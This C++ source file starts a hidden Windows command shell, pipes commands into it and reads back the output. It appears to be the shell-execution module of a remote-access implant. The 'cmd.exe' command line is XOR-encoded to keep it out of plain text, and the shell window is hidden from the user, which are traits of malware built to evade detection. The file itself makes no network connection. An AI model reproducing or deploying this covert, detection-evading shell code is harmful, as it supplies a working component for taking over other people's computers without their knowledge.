#include "terminal.h"

#include <thread>
#include <chrono>
#include <iostream>
#include <vector>
#include <string>
#include <windows.h>

HANDLE g_hShellStdinWrite  = NULL;
HANDLE g_hShellStdoutRead  = NULL;
HANDLE g_hShellProcess     = NULL;
bool   g_sessionActive     = false;

static const std::string END_MARKER = "___CMD_END___";

static std::string GetShellCommandLine() {
    // XOR-encoded bytes for "cmd.exe /D /Q" with key 0x5A
    unsigned char encoded[] = {
        0x39, 0x37, 0x3E, 0x74, 0x3F, 0x22, 0x3F,
        0x7A, 0x75, 0x1E, 0x7A, 0x75, 0x0B
    };
    const unsigned char key = 0x5A;

    std::string cmd;
    cmd.reserve(sizeof(encoded));

    for (unsigned char c : encoded) {
        cmd.push_back(static_cast<char>(c ^ key));
    }

    return cmd;
}

bool StartSession() {
    if (g_sessionActive) return true;

    HANDLE hChildStdinRead, hChildStdinWrite;
    HANDLE hChildStdoutRead, hChildStdoutWrite;
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };

    if (!CreatePipe(&hChildStdoutRead, &hChildStdoutWrite, &sa, 0)) return false;
    if (!CreatePipe(&hChildStdinRead, &hChildStdinWrite, &sa, 0)) {
        CloseHandle(hChildStdoutRead);
        CloseHandle(hChildStdoutWrite);
        return false;
    }

    SetHandleInformation(hChildStdinWrite, HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation(hChildStdoutRead, HANDLE_FLAG_INHERIT, 0);

    PROCESS_INFORMATION pi = {0};
    STARTUPINFO si = { sizeof(si) };
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdInput  = hChildStdinRead;
    si.hStdOutput = hChildStdoutWrite;
    si.hStdError  = hChildStdoutWrite;

    std::string cmdLine = GetShellCommandLine();
    std::vector<char> cmdBuf(cmdLine.begin(), cmdLine.end());
    cmdBuf.push_back('\0');

    if (!CreateProcess(NULL, cmdBuf.data(), NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi)) {
        CloseHandle(hChildStdinRead);
        CloseHandle(hChildStdinWrite);
        CloseHandle(hChildStdoutRead);
        CloseHandle(hChildStdoutWrite);
        return false;
    }

    CloseHandle(hChildStdinRead);
    CloseHandle(hChildStdoutWrite);

    g_hShellStdinWrite = hChildStdinWrite;
    g_hShellStdoutRead = hChildStdoutRead;
    g_hShellProcess    = pi.hProcess;
    CloseHandle(pi.hThread);
    g_sessionActive = true;
    return true;
}

void StopSession() {
    if (!g_sessionActive) return;

    std::string exitCmd = "exit\r\n";
    DWORD written;
    WriteFile(g_hShellStdinWrite, exitCmd.c_str(), (DWORD)exitCmd.size(), &written, NULL);

    WaitForSingleObject(g_hShellProcess, 2000);
    TerminateProcess(g_hShellProcess, 0);

    CloseHandle(g_hShellStdinWrite);
    CloseHandle(g_hShellStdoutRead);
    CloseHandle(g_hShellProcess);

    g_hShellStdinWrite = NULL;
    g_hShellStdoutRead = NULL;
    g_hShellProcess    = NULL;
    g_sessionActive    = false;
}

std::string FeedCommand(const std::string& cmd) {
    if (!g_sessionActive) return "No active session";

    std::string fullCmd = cmd + " & echo " + END_MARKER + "\r\n";
    std::cout << "[*] Sending command: " << fullCmd << std::endl;

    DWORD written;
    if (!WriteFile(g_hShellStdinWrite, fullCmd.c_str(), (DWORD)fullCmd.size(), &written, NULL)) {
        std::cerr << "[-] Error: Failed to write to terminal stdin.\n";
        return "Write to terminal failed";
    }

    std::string output;
    char buf[4096];
    DWORD read;
    DWORD bytesAvail = 0;

    while (ReadFile(g_hShellStdoutRead, buf, sizeof(buf), &read, NULL) && read > 0) {
        output.append(buf, read);
        std::cout << "[*] Read " << read << " bytes from terminal stdout.\n";

        if (output.find(END_MARKER) != std::string::npos) {
            std::this_thread::sleep_for(std::chrono::milliseconds(50));
            while (PeekNamedPipe(g_hShellStdoutRead, NULL, 0, NULL, &bytesAvail, NULL) && bytesAvail > 0) {
                if (ReadFile(g_hShellStdoutRead, buf, sizeof(buf), &read, NULL) && read > 0) {
                    output.append(buf, read);
                }
            }
            break;
        }
    }

    size_t markerPos = output.find(END_MARKER);
    if (markerPos != std::string::npos) {
        output.erase(markerPos);
        while (!output.empty() && (output.back() == '\n' || output.back() == '\r')) {
            output.pop_back();
        }
    }

    std::cout << "[*] Final output after cleanup:\n" << output << std::endl;
    return output;
}
